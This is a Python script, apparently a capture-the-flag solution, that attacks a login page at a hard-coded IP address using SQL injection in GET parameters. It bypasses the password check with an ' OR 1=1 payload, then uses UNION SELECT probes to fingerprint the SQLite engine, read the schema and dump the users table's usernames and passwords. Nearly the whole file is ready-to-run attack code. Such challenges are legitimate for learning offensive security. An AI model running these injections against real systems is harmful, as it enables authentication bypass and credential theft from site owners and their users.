#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Login Bypass - SQL Injection
تجاوز نموذج تسجيل الدخول عبر حقن SQL في معاملات GET، ثم تبصيم قاعدة البيانات
واستخراج جدول المستخدمين عبر UNION (التطبيق يعرض العمود الأول كاسم المستخدم).
Script output is English on purpose (Windows console is cp1252).
"""
import re
import sys
import time
import urllib.parse
import urllib.request

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

BASE = "http://63.177.115.86/w5/"

# The injection that bypasses the password check outright.
PAYLOAD = "' OR 1=1 -- -"

# Read-only UNION probes; the app echoes column 1 back as the "username".
PROBES = [
    ("engine version", "' UNION SELECT sqlite_version() -- -"),
    ("table names", "' UNION SELECT group_concat(name) FROM sqlite_master -- -"),
    ("schema", "' UNION SELECT sql FROM sqlite_master LIMIT 1 -- -"),
    ("credentials", "' UNION SELECT group_concat(username||':'||password, ' | ') "
                    "FROM users -- -"),
]

OK_RE = re.compile(r"<b>(.*?)</b>.*?<b>(MOI\{.*?\})</b>", re.S)


def login(user, pw="x", tries=3):
    """Send one login attempt; return (echoed_user, flag) or (None, None)."""
    qs = urllib.parse.urlencode({"user": user, "pass": pw})
    for attempt in range(1, tries + 1):
        try:
            with urllib.request.urlopen(BASE + "?" + qs, timeout=20) as r:
                body = r.read().decode("utf-8", "replace")
            break
        except Exception as exc:  # transient network hiccup - retry
            if attempt == tries:
                print(f"[-] request failed after {tries} tries: {exc}")
                return (None, None)
            time.sleep(2)
    m = OK_RE.search(body)
    return (m.group(1), m.group(2)) if m else (None, None)


def main():
    print(f"[*] target: {BASE}")

    # 1) Control request - prove the page does not just hand out the flag.
    who, _ = login("admin", "admin")
    print(f"[*] control (admin/admin): {'LOGGED IN' if who else 'rejected (expected)'}")

    # 2) The actual bypass.
    print(f"[*] payload: user={PAYLOAD!r}")
    who, flag = login(PAYLOAD)
    if not flag:
        print("[-] injection failed - is the target still up?")
        return 1
    print(f"[+] logged in as: {who}")

    # 3) Fingerprint + loot, for the write-up.
    for label, probe in PROBES:
        val, _ = login(probe)
        print(f"[+] {label:16}: {val}")

    print(f"\n[+] FLAG: {flag}")
    with open("flag.txt", "w", encoding="utf-8", newline="\n") as fh:
        fh.write(flag + "\n")
    print("[+] wrote flag.txt")
    return 0


if __name__ == "__main__":
    sys.exit(main())
